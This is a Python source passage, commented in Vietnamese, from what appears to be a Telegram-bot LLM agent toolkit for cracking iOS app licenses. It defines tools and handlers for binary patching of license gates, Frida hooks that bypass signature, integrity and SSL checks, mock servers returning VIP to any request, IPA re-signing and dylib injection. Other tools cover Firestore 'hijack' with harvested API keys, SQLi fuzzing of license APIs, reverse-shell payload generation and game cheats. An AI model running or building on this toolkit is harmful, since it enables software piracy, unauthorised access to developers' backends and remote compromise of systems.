    await send_doc(task.chat_id, pack, "🧪 SOP crack 5 lớp — full artifact")
    await send_doc(task.chat_id, report_path, "📄 Báo cáo chi tiết")
    await card.finish("✅ SOP hoàn tất")


# ═══════════════════════════════════════════════════════════════════════════════
# 26.11  AGENT TOOLBOX — 27 tool (giữ nguyên tool cũ + tool mới yêu cầu 5/6/10/11)
# ═══════════════════════════════════════════════════════════════════════════════
TOOL_SPECS: List[Dict[str, Any]] = [
    {"name": "run_shell", "description": "Chạy lệnh shell trên server (toolchain, nm, git, python…).",
     "args": {"cmd": "string", "timeout": "int=120"}},
    {"name": "list_files", "description": "Liệt kê file trong thư mục.",
     "args": {"path": "string='.'"}},
    {"name": "search_symbol", "description": "Tìm symbol trong binary (Mach-O/ELF/PE).",
     "args": {"path": "string", "name": "string", "exact": "bool=false", "limit": "int=20"}},
    {"name": "file_info", "description": "Thông tin binary/IPA/APK.", "args": {"path": "string"}},
    {"name": "strings", "description": "Lọc chuỗi ASCII trong file.",
     "args": {"path": "string", "pattern": "string|null", "min_len": "int=6", "limit": "int=200"}},
    {"name": "extract_keys", "description": "Bóc API key / URL / Firebase / JWT.",
     "args": {"path": "string"}},
    {"name": "disassemble", "description": "Disassemble vùng code.",
     "args": {"path": "string", "offset": "int", "size": "int=96"}},
    {"name": "read_bytes", "description": "Hexdump vùng dữ liệu.",
     "args": {"path": "string", "offset": "int", "size": "int=64"}},
    {"name": "patch_bytes", "description": "Vá byte (có expect_hex để verify).",
     "args": {"path": "string", "offset": "int", "hex_bytes": "string",
              "expect_hex": "string|null", "vaddr": "bool=false"}},
    {"name": "assemble", "description": "Assemble asm → hex.",
     "args": {"asm": "string", "arch": "string=arm64"}},
    {"name": "unpack_ipa", "description": "Giải nén IPA, trả app_dir + binary.",
     "args": {"path": "string"}},
    {"name": "zip_ipa", "description": "Đóng gói lại thư mục thành .ipa.",
     "args": {"folder_path": "string", "out_path": "string"}},
    {"name": "extract_api", "description": "Bới endpoint API trong IPA.",
     "args": {"path": "string"}},
    {"name": "kb_search", "description": "Tra cứu RAG (ký ức + repo đã học).",
     "args": {"query": "string", "k": "int=4"}},
    {"name": "learn_repo", "description": "Học repo GitHub vào RAG.",
     "args": {"repo": "string"}},
    {"name": "firestore_hijack", "description": "Đọc/ghi Firestore license bằng API key.",
     "args": {"api_key": "string", "project_id": "string", "uid": "string=null"}},
    {"name": "gen_mock_server", "description": "Sinh mock license server (python).",
     "args": {"port": "int=8080"}},
    {"name": "gen_frida_hook", "description": "Sinh script Frida hook 1 method.",
     "args": {"bundle_id": "string=null", "cls": "string", "method": "string",
              "ret_value": "string=true"}},
    {"name": "write_and_run_script", "description": "AI viết script python/bash rồi chạy, tự pip install.",
     "args": {"purpose": "string", "language": "string=python"}},
    {"name": "port_scan", "description": "Quét TCP port.",
     "args": {"host": "string", "ports": "string=top"}},
    {"name": "api_fuzz", "description": "Fuzz API license bằng payload SQLi/bypass.",
     "args": {"url": "string", "param": "string=license_key"}},
    {"name": "reverse_shell", "description": "Sinh payload reverse shell + listener.",
     "args": {"lhost": "string", "lport": "int"}},
    {"name": "game_framework", "description": "Sinh khung tool hack game (esp/dll/aimbot/trainer/lua).",
     "args": {"game": "string", "kind": "string=esp"}},
    {"name": "memory_tool", "description": "Sinh tool đọc/ghi memory cho process (Cheat Engine style).",
     "args": {"process": "string", "module": "string=null"}},
    {"name": "crack_sop", "description": "Chạy SOP crack 5 lớp trên IPA đang giữ.",
     "args": {"path": "string=null"}},
    {"name": "send_file", "description": "Gửi file trên server về chat Telegram.",
     "args": {"path": "string"}},
    {"name": "project_scaffold", "description": "Tạo khung dự án nhiều file + README.",
     "args": {"request": "string"}},
    # ── 2.1 · mục 17: cross-platform (ELF / PE / DEX / APK) ──
    {"name": "apk_scan", "description": "Soi APK: manifest, classes.dex, ABI, ELF từng .so, packer, secret.",
     "args": {"path": "string", "unzip": "bool=false"}},
    {"name": "binary_info_x", "description": "Header ELF / PE / DEX / APK chuyên sâu (arch, entry, section, imports).",
     "args": {"path": "string"}},
    # ── 2.3 · mục 1: crack IPA + server key (chống crash) ──
    {"name": "serverkey_scan",
     "description": "Phân loại server key của IPA: UDID / license tool (JWT/HMAC) / FairPlay + endpoint + key nghi vấn.",
     "args": {"path": "string"}},
    {"name": "serverkey_crack",
     "description": "SOP crack IPA có server key: scan → patch an toàn → hook request/integrity/UDID → mock license server → báo cáo.",
     "args": {"path": "string", "udid": "string|null"}},
    {"name": "request_capture_script",
     "description": "Sinh script Frida bắt request/response (NSURLSession/NSURLConnection) + log JSON.",
     "args": {"save": "bool=true"}},
    {"name": "udid_guard_script",
     "description": "Sinh script Frida chặn crash do UDID lệch (identifierForVendor != nil).",
     "args": {"udid": "string|null"}},
    {"name": "integrity_hooks_script",
     "description": "Sinh script Frida hook integrity (SecKeyVerifySignature/CC_SHA256/SecTrust).",
     "args": {"save": "bool=true"}},
    # ── 2.3 · mục 3: sửa source đa ngôn ngữ trong zip ──
    {"name": "srcpatch_list",
     "description": "Liệt kê file source + cấu trúc (hàm/class + dòng) trong zip.",
     "args": {"path": "string"}},
    {"name": "srcpatch_zip",
     "description": "Sửa source đa ngôn ngữ trong zip (C/.m/.h/Swift/Python...): backup + validate + diff. "
                    "edits = [{file, find|regex, replace, all}] hoặc instruction để AI tự đề xuất.",
     "args": {"path": "string", "edits": "array|null", "instruction": "string|null"}},
    # ── 2.4 · VIP key crack kit (chống crash) ──
    {"name": "vip_key_scan",
     "description": "Phân loại server key IPA (UDID / JWT / HMAC / license-key / RevenueCat / "
                    "Firebase / Supabase / FairPlay) + endpoint + key ứng viên + kế hoạch crack.",
     "args": {"path": "string|null"}},
    {"name": "vip_key_pipeline",
     "description": "Chạy full quy trình crack key IPA: scan → sinh hook → patch bool (tự dò offset) "
                    "→ ký lại → mock server → zip kit + báo cáo.",
     "args": {"path": "string|null", "udid": "string|null"}},
    {"name": "vip_frida_hooks",
     "description": "Sinh hook Frida: SecKeyVerifySignature/SecKeyRawVerify, CC_SHA256/CC_MD5, "
                    "CCCrypt/CCHmac, license check ObjC+Swift, keychain, UDID pin, SSL unpin, redirect mock.",
     "args": {"path": "string|null", "udid": "string|null", "mock_host": "string|null"}},
    {"name": "vip_decrypt_blob",
     "description": "Giải mã blob (base64/hex) bằng key: AES-GCM/CBC/CTR/ECB, ChaCha20, RSA, XOR. "
                    "Không có key thì tự thử key bóc từ binary + XOR brute.",
     "args": {"blob": "string", "key": "string|null", "iv": "string|null"}},
    {"name": "vip_decrypt_capture",
     "description": "Đọc file capture.jsonl của hook → liệt kê request/response, giải mã body "
                    "(tự dùng key runtime bắt được từ CCCrypt/CCHmac).",
     "args": {"path": "string", "key": "string|null"}},
    {"name": "vip_mock_server",
     "description": "Sinh mock license server trả VIP cho mọi request, replay response thật, "
                    "mã hoá lại AES-GCM/CBC/XOR hoặc JWT HS256.",
     "args": {"path": "string|null", "port": "int=8080"}},
    {"name": "vip_patch_safe",
     "description": "Vá byte an toàn trong binary Mach-O: có expect, tự dò lại offset lệch, "
                    "chỉ vá __text, backup + verify + rollback. patches=[{vaddr|offset, expect, bytes, label}].",
     "args": {"path": "string", "patches": "array|null"}},
    {"name": "vip_resign_ipa",
     "description": "Strip chữ ký cũ + sinh entitlements + ký lại IPA bằng ldid/codesign rồi đóng gói.",
     "args": {"path": "string|null", "bundle_id": "string|null"}},
    {"name": "vip_auto_scan",
     "description": "Mục 4 · soi IPA thật: ObjC class/method/IMP, symbol, string, endpoint, JWT, "
                    "FairPlay → xếp hạng target bản quyền (isLicensed / validateReceipt / verify_license…) "
                    "kèm lý do. Dùng trước khi hook/patch để biết vá đúng chỗ nào.",
     "args": {"path": "string|null"}},
    {"name": "vip_auto_crack",
     "description": "Mục 4 · crack tự động theo phân tích: scan → rank target → sinh hook Frida "
                    "trỏ đúng selector/address → patch đúng IMP (return false → true, có backup + "
                    "verify + rollback, FairPlay thì không patch mù) → mock license server → ký lại "
                    "IPA (ldid/codesign/zsign, không có thì ad-hoc nội bộ) → zip kit + báo cáo.",
     "args": {"path": "string|null", "udid": "string|null", "capture": "string|null",
              "mock_host": "string|null"}},
    {"name": "vip_sign_ipa",
     "description": "Ký lại IPA không cần macOS: strip chữ ký cũ, sinh entitlements, ký Frameworks/"
                    "dylib/appex trước rồi binary chính; tự verify từng page hash. Có ldid/codesign/"
                    "zsign thì dùng, không có thì ký ad-hoc bằng CodeDirectory nội bộ.",
     "args": {"path": "string|null", "bundle_id": "string|null"}},
    {"name": "license_crack",
     "description": "Crack license key cho MỌI IPA (ObjC / Swift / Flutter / Unity / native / Go): "
                    "vá import xác thực (SecKeyVerifySignature, CC_SHA256…), hàm bool VIP, gate void, "
                    "chuỗi license trong __cstring + .strings đa ngữ, pinning, symbol license, "
                    "anti-debug, xác thực chữ ký server, truy ngược xref từ chuỗi license về đúng hàm. "
                    "Mỗi bản vá verify byte đọc lại từ file + chứng minh ngoài vùng vá 0 byte đổi. "
                    "Xuất IPA đã vá + kit (hook Frida selector thật, mock server, resign.sh, báo cáo).",
     "args": {"path": "string|null", "dry_run": "bool=false"}},
    {"name": "u1_scan",
     "description": "U1 · phân tích IPA/app: nhận runtime (ObjC/Swift/Flutter/Unity/RN/C++/Go), "
                    "chained fixups, arm64e, FairPlay, header room, state (plist/sqlite/json), "
                    "dấu hiệu jailbreak/anti-debug/integrity, endpoint. Trả facts để chọn chiến lược.",
     "args": {"path": "string|null"}},
    {"name": "ipa_master_crack",
     "description": "MASTER crack IPA/App iOS (1-click): tự kiểm FairPlay → quét MỌI gate license/key/"
                    "VIP/trial/jailbreak/debug (objc + strings + disasm, không cần biết trước) → vá ARM64 "
                    "(ret/true/đảo nhánh, mỗi vá đã disasm xác minh trước khi ghi) → ký ad-hoc lại "
                    "(ldid/plutil) → VERIFY byte + LC_CODE_SIGNATURE trên chính file IPA đã đóng gói → "
                    "trả IPA crack + bảng vá VA/offset/byte cũ→mới. Giữ nguyên 100% chức năng app.",
     "args": {"path": "string|null (mặc định file .ipa đã gửi lên)", "mode": "ret|true|auto",
              "extra_selectors": "array<string>|null thêm tên selector gate cần vá"}},
    {"name": "u1_crack",
     "description": "U1 · pipeline đầy đủ: phân tích → ma trận chiến lược (có fallback) → sinh hook "
                    "JS đa tầng (net 7 tầng + unpin, state đa nguồn, antidetect, runtime-specific) → "
                    "chèn dylib (chèn thẳng / rebuild chained fixups / repoint) → mock server → báo cáo.",
     "args": {"path": "string|null", "udid": "string|null", "inject": "bool=true"}},
    {"name": "u1_hooks",
     "description": "U1 · chỉ sinh hook JS theo runtime, trả danh sách file + kiểm cú pháp.",
     "args": {"path": "string|null"}},
    {"name": "u1_inject",
     "description": "U1 · chèn 1 dylib vào binary/IPA, tự chọn đường: header còn chỗ → chèn thẳng; "
                    "hết chỗ → page-shift + rebuild chained fixups + relocate pointer; "
                    "không được → repoint dylib có sẵn. Luôn verify lại sau khi ghi.",
     "args": {"path": "string|null", "dylib": "string=@executable_path/Frameworks/FridaGadget.dylib"}},
    {"name": "u2_scan",
     "description": "U2 · nhận runtime thật (Flutter/Unity IL2CPP/Swift/RN-Hermes/native), bóc "
                    "snapshot Dart, global-metadata.dat, __swift5_types, Hermes bytecode, symbol+xref "
                    "arm64; trả class/method/string license + hook + patch gợi ý.",
     "args": {"path": "string|null", "engines": "string|null"}},
    {"name": "u2_engines",
     "description": "U2 · chạy đúng engine theo runtime rồi xuất báo cáo + hook zip. Dùng khi cần "
                    "biết app viết bằng gì và nên hook/patch ở tầng nào.",
     "args": {"path": "string|null", "engines": "string|null"}},
]


def search_symbols_in(path: Path, name: str, exact: bool = False, limit: int = 20) -> str:
    """Tìm symbol: ưu tiên lief → nm → quét chuỗi. Trả text cho LLM đọc."""
    name = (name or "").strip()
    if not name:
        raise V89Error("search_symbol cần 'name'")
    rows: List[str] = []
    if HAS_LIEF:
        with contextlib.suppress(Exception):
            parsed = lief.parse(str(path))  # type: ignore[union-attr]
            syms = list(getattr(parsed, "symbols", []) or [])
            for sym in syms:
                sname = str(getattr(sym, "name", "") or "")
                if not sname:
                    continue
                if (sname == name) if exact else (name.lower() in sname.lower()):
                    rows.append(f"{sname} | {getattr(sym, 'value', 0):#x} | "
                                f"{'ext' if getattr(sym, 'is_external', False) else 'loc'}")
                if len(rows) >= limit:
                    break
    if not rows and _which("nm"):
        with contextlib.suppress(Exception):
            out = subprocess.run([_which("nm", "-D") or "nm", "-D", str(path)],
                                 capture_output=True, text=True, timeout=45).stdout
            for line in out.splitlines():
                parts = line.split()
                if len(parts) < 3:
                    continue
                sname = parts[2]
                if (sname == name) if exact else (name.lower() in sname.lower()):
                    rows.append(f"{sname} | 0x{parts[0]} | {parts[1]}")
                if len(rows) >= limit:
                    break
    if not rows:
        data = path.read_bytes()
        needle = name.encode()
        for m in re.finditer(re.escape(needle), data):
            rows.append(f"(chuỗi thô) offset=0x{m.start():x}")
            if len(rows) >= limit:
                break
    if not rows:
        return f"Không thấy symbol khớp '{name}'."
    return "\n".join(["name | vaddr | kind"] + rows)


def _allowed_path_roots() -> List[Path]:
    """Các gốc được phép cho tham số đường dẫn của tool.

    Mặc định = workspace (BASE). Thêm gốc khác qua env V89_ALLOW_PATHS (':' phân tách)
    khi chạy trên máy chủ riêng (vd /root/ipa:/mnt/data).
    """
    roots: List[Path] = []
    for p in [BASE] + [Path(x) for x in (os.getenv("V89_ALLOW_PATHS") or "").split(":") if x.strip()]:
        try:
            roots.append(Path(p).expanduser().resolve())
        except Exception:
            continue
    return roots


_PATH_KEYS = ("path", "file", "ipa", "zip", "binary", "dll", "out", "output", "dir",
              "work", "workdir", "src", "dst", "dest", "backup", "dylib", "input")


def _check_tool_path(key: str, value: str) -> None:
    """Chặn path thoát khỏi workspace: '..', đường dẫn tuyệt đối lạ, '~', symlink xuyên ra ngoài."""
    if "\x00" in value:
        raise V89Error(f"tham số '{key}' chứa ký tự không hợp lệ")
    raw = value.strip()
    if not raw:
        return
    if raw.startswith("~"):
        raise V89Error(f"đường dẫn '{key}' không được dùng '~' — dùng đường dẫn trong workspace")
    p = Path(raw)
    if ".." in p.parts:
        raise V89Error(f"đường dẫn '{key}' không hợp lệ (chứa '..')")
    if not p.is_absolute():
        return
    try:
        resolved = p.resolve()
    except Exception as exc:  # noqa: BLE001
        raise V89Error(f"đường dẫn '{key}' không đọc được: {exc}") from exc
    for root in _allowed_path_roots():
        if resolved == root or root in resolved.parents:
            return
    raise V89Error(
        f"đường dẫn '{key}' nằm ngoài workspace — chỉ cho phép trong {BASE} "
        f"(hoặc thêm gốc qua V89_ALLOW_PATHS)")


def _sanitize_tool_args(args: Any) -> Dict[str, Any]:
    """2.5 · chuẩn hoá tham số agent đưa vào tool (chống path lạ + chuỗi quá dài).

    Trước đây hàm này bị gọi nhưng KHÔNG hề được định nghĩa → mọi tool call của
    agent ném NameError (agent coi như chết im lặng). Thêm lại bản an toàn.

    2.6: bản 2.5 chỉ chặn '..', đường dẫn tuyệt đối như /etc/passwd vẫn lọt →
    tool đọc file hệ thống được. Giờ mọi path tuyệt đối phải nằm trong workspace
    (hoặc gốc khai báo qua V89_ALLOW_PATHS), có resolve() nên cả symlink cũng chặn.
    """
    if args is None:
        return {}
    if not isinstance(args, dict):
        raise V89Error("tham số tool phải là object JSON")
    out: Dict[str, Any] = {}
    for k, v in args.items():
        key = str(k)[:64]
        if isinstance(v, str):
            if "\x00" in v:
                raise V89Error(f"tham số '{key}' chứa ký tự không hợp lệ")
            if key.lower() in _PATH_KEYS:
                _check_tool_path(key, v)
            out[key] = v[:8000]
        elif isinstance(v, bool) or isinstance(v, (int, float)):
            out[key] = v
        elif isinstance(v, (list, dict)):
            try:
                out[key] = json.loads(json.dumps(v, ensure_ascii=False, default=str))
            except Exception:
                out[key] = str(v)[:8000]
            if key.lower() in _PATH_KEYS or key.lower().endswith("paths"):
                for item in (v if isinstance(v, list) else []):
                    if isinstance(item, str):
                        _check_tool_path(key, item)
        elif v is None:
            out[key] = None
        else:
            out[key] = str(v)[:8000]
    return out


class ToolBox41:
    """Bộ tool cho agent. Mỗi tool trả string; lỗi trả '❌ ...' để LLM tự sửa."""

    def __init__(self, user_id: int, chat_id: int):
        self.user_id = user_id
        self.chat_id = chat_id
        self.handlers: Dict[str, Callable[[Dict[str, Any]], Any]] = {
            "run_shell": self.t_shell,
            "list_files": self.t_list_files,
            "search_symbol": self.t_search_symbol,
            "file_info": self.t_file_info,
            "strings": self.t_strings,
            "extract_keys": self.t_extract_keys,
            "disassemble": self.t_disassemble,
            "read_bytes": self.t_read_bytes,
            "patch_bytes": self.t_patch_bytes,
            "assemble": self.t_assemble,
            "unpack_ipa": self.t_unpack_ipa,
            "zip_ipa": self.t_zip_ipa,
            "extract_api": self.t_extract_api,
            "kb_search": self.t_kb_search,
            "learn_repo": self.t_learn_repo,
            "firestore_hijack": self.t_firestore,
            "gen_mock_server": self.t_mock_server,
            "gen_frida_hook": self.t_frida_hook,
            "write_and_run_script": self.t_script,
            "port_scan": self.t_port_scan,
            "api_fuzz": self.t_api_fuzz,
            "reverse_shell": self.t_revshell,
            "game_framework": self.t_game,
            "memory_tool": self.t_memtool,
            "crack_sop": self.t_crack_sop,
            "send_file": self.t_send_file,
            "project_scaffold": self.t_project,
            # 2.1 · mục 17
            "apk_scan": self.t_apk_scan,
            "binary_info_x": self.t_file_info,
            # 2.3 · mục 1 + 3
            "serverkey_scan": self.t_serverkey_scan,
            "serverkey_crack": self.t_serverkey_crack,
            "request_capture_script": self.t_request_capture,
            "udid_guard_script": self.t_udid_guard,
            "integrity_hooks_script": self.t_integrity_hooks,
            "srcpatch_list": self.t_srcpatch_list,
            "srcpatch_zip": self.t_srcpatch_zip,
            # 2.4 · VIP key crack kit
            "vip_key_scan": self.t_vip_key_scan,
            "vip_key_pipeline": self.t_vip_key_pipeline,
            "vip_frida_hooks": self.t_vip_hooks,
            "vip_decrypt_blob": self.t_vip_decrypt_blob,
            "vip_decrypt_capture": self.t_vip_decrypt_capture,
            "vip_mock_server": self.t_vip_mock,
            "vip_patch_safe": self.t_vip_patch,
            "vip_resign_ipa": self.t_vip_resign,
            "vip_auto_scan": self.t_vip_auto_scan,
            "vip_auto_crack": self.t_vip_auto_crack,
            "vip_sign_ipa": self.t_vip_sign,
            "license_crack": self.t_license_crack,
            "ipa_master_crack": self.t_ipa_master_crack,
            "u1_scan": self.t_u1_scan,
            "u1_crack": self.t_u1_crack,
            "u1_hooks": self.t_u1_hooks,
            "u1_inject": self.t_u1_inject,
            "u2_scan": self.t_u2_scan,
            "u2_engines": self.t_u2_engines,
        }

    @staticmethod
    def _resolve_path(raw: Any) -> Path:
        """Wrapper để mọi tool path-arg chặn escape workspace."""
        return _safe_workspace_path(raw)

    # ── 2.7 · VIP AUTO (mục 4) ────────────────────────────────────────────
    def t_vip_auto_scan(self, a: Dict[str, Any]) -> str:
        if _vauto is None:
            return "❌ thiếu module vip_auto.py"
        ipa = self._resolve_ipa_arg(a.get("path"))
        if not ipa:
            return "❌ chưa có IPA — gửi file .ipa lên trước hoặc truyền path"
        sc = _vauto.scan(ipa, user_dir(self.user_id) / "vip")
        if not sc.get("ok"):
            return f"❌ {sc.get('error')}"
        targets = _vauto.rank_targets(sc)
        lines = [f"bundle={sc['bundle_id']} v{sc['version']} arch={sc['arch']} "
                 f"fairplay={'BẬT' if sc['encrypted'] else 'tắt'}",
                 f"objc: {len(sc['classes'])} class / {sc['objc_methods']} method · "
                 f"symbol: {len(sc['symbols'])} · url: {len(sc['urls'])} · jwt: {len(sc['jwts'])}",
                 f"framework: {', '.join(sc['frameworks']) or '—'}"]
        if targets:
            lines.append("\ntarget bản quyền (điểm cao trước):")
            for i, t in enumerate(targets[:15], 1):
                dest = (f"{t['class']} {t['selector']}" if t["type"] == "objc"
                        else f"{t['name']} @{hex(t['addr'])}")
                lines.append(f"  {i}. [{t['score']}] {dest} → trả {t['ret']} "
                             f"({', '.join(t['why'][:4])})")
        else:
            lines.append("\n⚠️ không thấy class/hàm nào khớp từ khoá bản quyền — "
                         "app check server thuần / obfuscate / Flutter-Unity → dùng hook mạng + mock.")
        if sc.get("keywords"):
            lines.append("chuỗi nghi vấn: " + " | ".join(sc["keywords"][:8]))
        return "\n".join(lines)[:3500]

    def t_vip_auto_crack(self, a: Dict[str, Any]) -> str:
        if _vauto is None:
            return "❌ thiếu module vip_auto.py"
        ipa = self._resolve_ipa_arg(a.get("path"))
        if not ipa:
            return "❌ chưa có IPA — gửi file .ipa lên trước hoặc truyền path"
        cap = a.get("capture")
        capture = self._resolve_path(cap) if cap else None
        if capture is not None and not capture.exists():
            capture = None
        inject = a.get("inject")
        inject = True if inject is None else bool(inject)
        res = _vauto.auto_crack(ipa, user_dir(self.user_id) / "vip",
                                str(a.get("udid") or ""), str(a.get("mock_host") or ""),
                                8080, capture, do_inject=inject)
        if not res.get("ok"):
            return f"❌ {res.get('error')}"
        out = [res.get("report") or ""]
        out.append("\n↳ " + _vauto.summarize(res))
        if res.get("zip"):
            out.append(f"zip: {res['zip']}")
        if res.get("artifact"):
            out.append(f"ipa: {res['artifact']}")
        return "\n".join(out)[:4000]

    def t_vip_sign(self, a: Dict[str, Any]) -> str:
        if _ipasign is None:
            return "❌ thiếu module ipasign.py"
        ipa = self._resolve_ipa_arg(a.get("path"))
        if not ipa:
            return "❌ chưa có IPA"
        res = _ipasign.sign_ipa(ipa, user_dir(self.user_id) / "vip",
                                bundle_id=str(a.get("bundle_id") or ""))
        if not res.get("ok"):
            return f"❌ {res.get('error')}"
        v = res.get("verify") or {}
        return (f"✅ ký bằng {res.get('tool')} · {len(res.get('signed') or [])} binary · "
                f"{v.get('n_code')} page OK · lỗi {v.get('bad_pages')}\n"
                f"ipa: {res.get('artifact')}")

    # ── U1 · universal engine ─────────────────────────────────────────────
    def _u1_target(self, raw: Any) -> Optional[Path]:
        if raw:
            p = self._resolve_path(raw)
            if p.exists():
                return p
        return self._resolve_ipa_arg(None)

    # ── U2 · runtime engines ──────────────────────────────────────────────
    def t_u2_scan(self, a: Dict[str, Any]) -> str:
        if _u2 is None:
            return "❌ thiếu module runtime_u2.py"
        tgt = self._u1_target(a.get("path"))
        if not tgt:
            return "❌ chưa có IPA/app — gửi file lên trước"
        work = user_dir(self.user_id) / "u2" / f"scan_{int(time.time())}"
        eng = (a.get("engines") or "").strip()
        res = _u2.run_u2(tgt, work, eng.split(",") if eng else None)
        if not res.get("ok"):
            return f"❌ U2: {res.get('error')}"
        return _u2.summarize(res).replace("<b>", "").replace("</b>", "")

    def t_u2_engines(self, a: Dict[str, Any]) -> str:
        if _u2 is None:
            return "❌ thiếu module runtime_u2.py"
        tgt = self._u1_target(a.get("path"))
        if not tgt:
            return "❌ chưa có IPA/app"
        work = user_dir(self.user_id) / "u2" / f"eng_{int(time.time())}"
        eng = (a.get("engines") or "").strip()
        res = _u2.run_u2(tgt, work, eng.split(",") if eng else None)
        if not res.get("ok"):
            return f"❌ U2: {res.get('error')}"
        out = [_u2.summarize(res).replace("<b>", "").replace("</b>", "")]
        out.append("hooks: " + ", ".join(Path(h).name for h in res.get("hooks") or []))
        out.append("report: " + str(res.get("report")))
        return "\n".join(out)

    def t_license_crack(self, a: Dict[str, Any]) -> str:
        if _lc is None:
            return "❌ thiếu module licensecrack.py"
        ipa = self._resolve_ipa_arg(a.get("path"))
        if not ipa:
            return "❌ chưa có IPA — gửi file .ipa lên trước hoặc truyền path"
        work = user_dir(self.user_id) / "lc" / f"{slugify(ipa.stem)}_{int(time.time())}"
        dry = bool(a.get("dry_run"))
        eng = _lc.Engine(ipa, work / "engine", dry_run=dry)
        out = work / f"{ipa.stem}_CRACKED.ipa"
        rep = eng.run(out)
        verdict = rep.get("verdict")
        if verdict == "FAIRPLAY_ENCRYPTED":
            return ("❌ KHÔNG vá tĩnh được: binary còn mã hoá FairPlay (cryptid=1).\n"
                    "Cần dump binary từ máy đã jailbreak (frida-ios-dump) rồi đưa IPA đã giải mã vào.")
        if verdict == "NO_PATCH":
            return ("⚠️ CHƯA crack: không tìm được điểm vá nào trong binary "
                    "(app strip metadata + không gọi hàm xác thực ngoài).\n"
                    "→ Cần hook runtime: dùng kit hooks.js, hoặc chạy MEGA để sinh hook theo runtime.")
        if verdict != "PATCHED":
            return f"❌ {verdict}: " + "; ".join(str(w) for w in (rep.get("warnings") or [])[:3])
        kit = work / "kit"
        files = _lc.write_kit(eng, kit)
        ok_js, err_js = _lc.check_js(kit / "hooks.js")
        counts = rep.get("counts") or {}
        lines = [f"✅ ĐÃ CRACK — {len(rep.get('patches') or [])} điểm vá trên binary thật"]
        lines += [f"  · {k}: {v}" for k, v in counts.items()]
        lines.append(f"verify: {sum(1 for p in rep['patches'] if p.get('verified'))}/"
                     f"{len(rep['patches'])} byte khớp, ngoài vùng vá 0 byte đổi")
        lines.append(f"IPA đã vá: {out}")
        lines.append(f"kit: {kit} ({len(files)} file) · hooks.js "
                     f"{'OK' if ok_js else 'LỖI: ' + err_js[:120]}")
        return "\n".join(lines)

    def t_ipa_master_crack(self, a: Dict[str, Any]) -> str:
        """MASTER IPA pipeline: FairPlay check → objc scan → vá ARM64 gate → ký ad-hoc → verify."""
        if _ipa_master is None:
            return "❌ thiếu module ipa_master.py"
        ipa = self._resolve_ipa_arg(a.get("path") or a.get("ipa"))
        if not ipa:
            return "❌ chưa có IPA — gửi file .ipa lên trước hoặc truyền path"
        mode = str(a.get("mode") or "auto").strip().lower()
        extra = a.get("extra_selectors") or []
        max_patches = int(a.get("max_patches") or 600)
        work = user_dir(self.user_id) / "ipa_master" / f"{slugify(ipa.stem)}_{int(time.time())}"
        try:
            report = _ipa_master.crack(ipa, work, mode=mode,
                                       extra_selectors=extra, max_patches=max_patches)
        except Exception as e:  # noqa: BLE001
            return f"❌ Lỗi pipeline: {e}"
        return _ipa_master.format_report(report)

    def t_u1_scan(self, a: Dict[str, Any]) -> str:
        if _u1 is None:
            return "❌ thiếu module universal.py"
        tgt = self._u1_target(a.get("path"))
        if not tgt:
            return "❌ chưa có IPA/app — gửi file lên trước"
        f = _u1.analyze_bundle(tgt, user_dir(self.user_id) / "u1")
        if not f.get("ok"):
            return f"❌ {f.get('error')}"
        lines = [f"bundle={f['bundle_id']} v{f['version']} · {f['arch']}",
                 "runtime: " + ", ".join(f"{k}:{v['score']}" for k, v in f["runtime_rank"][:5]),
                 f"chính: {f['primary_runtime']} · chained={f['chained_fixups']} "
                 f"{f.get('chained_format')} · header_room={f['header_room']}B · "
                 f"fairplay={'BẬT' if f['encrypted'] else 'tắt'}"]
        if f.get("storage"):
            lines.append("state: " + " | ".join(f"{s['file']}" for s in f["storage"][:5]))
        for label, key in (("jb", "jailbreak_words"), ("dbg", "debug_words"),
                           ("integrity", "integrity_words")):
            if f.get(key):
                lines.append(f"{label}: {', '.join(f[key][:6])}")
        if f.get("urls"):
            lines.append("endpoint: " + " | ".join(f["urls"][:5]))
        return "\n".join(lines)[:3500]

    def t_u1_crack(self, a: Dict[str, Any]) -> str:
        if _u1 is None:
            return "❌ thiếu module universal.py"
        tgt = self._u1_target(a.get("path"))
        if not tgt:
            return "❌ chưa có IPA/app"
        work = user_dir(self.user_id) / "u1" / f"{slugify(tgt.stem)}_{int(time.time())}"
        inj = a.get("inject")
        res = _u1.universal_crack(tgt, work, None, udid=str(a.get("udid") or ""),
                                  do_inject=True if inj is None else bool(inj))
        if not res.get("ok"):
            return f"❌ {res.get('error')}"
        return _u1.summarize(res) + f"\nthư mục: {work}"

    def t_u1_hooks(self, a: Dict[str, Any]) -> str:
        if _u1 is None:
            return "❌ thiếu module universal.py"
        tgt = self._u1_target(a.get("path"))
        if not tgt:
            return "❌ chưa có IPA/app"
        f = _u1.analyze_bundle(tgt, user_dir(self.user_id) / "u1")
        if not f.get("ok"):
            return f"❌ {f.get('error')}"
        hooks = _u1.gen_hooks(f)
        out = user_dir(self.user_id) / "u1" / f"hooks_{int(time.time())}"
        out.mkdir(parents=True, exist_ok=True)
        rows = []
        for name, js in hooks.items():
            (out / name).write_text(js, encoding="utf-8")
            chk = _u1.js_check(js)
            rows.append(f"{name} {len(js)}B cú pháp={'OK' if chk.get('ok') else chk.get('error')}")
        return f"runtime={f['primary_runtime']}\n" + "\n".join(rows) + f"\n→ {out}"

    def t_u1_inject(self, a: Dict[str, Any]) -> str:
        if _u1 is None:
            return "❌ thiếu module universal.py"
        tgt = self._u1_target(a.get("path"))
        if not tgt:
            return "❌ chưa có file"
        dylib = str(a.get("dylib") or "@executable_path/Frameworks/FridaGadget.dylib")
        if tgt.suffix.lower() == ".ipa":
            work = user_dir(self.user_id) / "u1" / f"inj_{int(time.time())}"
            r = _u1.build_patched_ipa(tgt, work, dylib)
        else:
            dst = tgt.with_suffix(tgt.suffix + ".u1")
            r = _u1.inject_binary_file(tgt, dylib, dst)
            r["out"] = str(dst)
        if not r.get("ok"):
            return f"❌ {r.get('error')}\n↳ fallback: frida -U -f <bundle> -l u1_all.js"
        method = r.get("method") or r.get("inject", {}).get("method")
        v = r.get("inject", {}).get("verify") or r.get("verify") or {}
        return (f"✅ chèn bằng {method}\nfile: {r.get('out')}\n"
                f"verify: {'OK' if v.get('ok') else v.get('problems')}")

    def catalog(self) -> str:
        return json.dumps(TOOL_SPECS, ensure_ascii=False, indent=1)

    # ── 2.4 · VIP key crack kit ────────────────────────────────────────────
    def t_vip_key_scan(self, a: Dict[str, Any]) -> str:
        if _vip is None:
            return "❌ thiếu module rekit_vip.py"
        ipa = self._resolve_ipa_arg(a.get("path"))
        if not ipa:
            return "❌ chưa có IPA — gửi file .ipa lên trước hoặc truyền path"
        res = _vip.classify_ipa(ipa, user_dir(self.user_id) / "vip")
        if not res.get("ok"):
